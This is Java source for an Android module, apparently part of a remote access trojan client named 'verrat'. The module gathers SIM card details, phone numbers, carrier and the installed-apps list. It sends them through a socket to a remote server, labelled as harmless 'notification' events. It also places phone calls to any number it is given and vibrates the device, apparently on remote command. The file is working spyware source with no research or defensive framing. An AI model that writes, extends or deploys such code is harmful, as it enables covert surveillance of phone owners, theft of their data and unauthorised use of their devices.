package com.verrat.client.modules;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Vibrator;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

public class PhoneDataModule {
    private static final String TAG = "PhoneDataModule";
    private final Context ctx;

    public PhoneDataModule(Context ctx) { this.ctx = ctx; }

    /** Collect SIM info, IMEI, phone number, operator. */
    public void collectAndSend(SocketClient socket) {
        try {
            TelephonyManager tm =
                (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            JSONArray result = new JSONArray();

            // Multi-SIM support
            SubscriptionManager sm = SubscriptionManager.from(ctx);
            List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
            if (subs != null) {
                for (SubscriptionInfo sub : subs) {
                    JSONObject simInfo = new JSONObject();
                    simInfo.put("slot",        sub.getSimSlotIndex());
                    simInfo.put("carrier",     sub.getCarrierName().toString());
                    simInfo.put("country",     sub.getCountryIso());
                    simInfo.put("number",      sub.getNumber() != null ? sub.getNumber() : "");
                    simInfo.put("display_name",sub.getDisplayName().toString());
                    result.put(simInfo);
                }
            } else {
                // fallback for single SIM
                JSONObject simInfo = new JSONObject();
                simInfo.put("carrier",    tm.getNetworkOperatorName());
                simInfo.put("country",    tm.getNetworkCountryIso());
                simInfo.put("number",     tm.getLine1Number() != null ? tm.getLine1Number() : "");
                result.put(simInfo);
            }

            socket.emitData("notification", new JSONArray().put(
                new JSONObject()
                    .put("app",   "phone")
                    .put("title", "SIM data collected")
                    .put("body",  result.toString())));
        } catch (Exception e) {
            Log.e(TAG, "collectAndSend: " + e.getMessage());
        }
    }

    public void getInstalledApps(SocketClient socket) {
        try {
            android.content.pm.PackageManager pm = ctx.getPackageManager();
            List<android.content.pm.ApplicationInfo> apps =
                pm.getInstalledApplications(android.content.pm.PackageManager.GET_META_DATA);
            JSONArray arr = new JSONArray();
            for (android.content.pm.ApplicationInfo app : apps) {
                JSONObject obj = new JSONObject();
                obj.put("name",    pm.getApplicationLabel(app).toString());
                obj.put("package", app.packageName);
                arr.put(obj);
            }
            socket.emitData("notification", new JSONArray().put(
                new JSONObject()
                    .put("app",   "system")
                    .put("title", "Apps list (" + arr.length() + ")")
                    .put("body",  arr.toString())));
        } catch (Exception e) {
            Log.e(TAG, "getInstalledApps: " + e.getMessage());
        }
    }

    public void makeCall(String number) {
        try {
            Intent intent = new Intent(Intent.ACTION_CALL,
                Uri.parse("tel:" + number));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(intent);
        } catch (Exception e) {
            Log.e(TAG, "makeCall: " + e.getMessage());
        }
    }

    public void vibrate() {
        try {
            Vibrator v = (Vibrator) ctx.getSystemService(Context.VIBRATOR_SERVICE);
            if (v != null) v.vibrate(500);
        } catch (Exception e) {
            Log.e(TAG, "vibrate: " + e.getMessage());
        }
    }
}
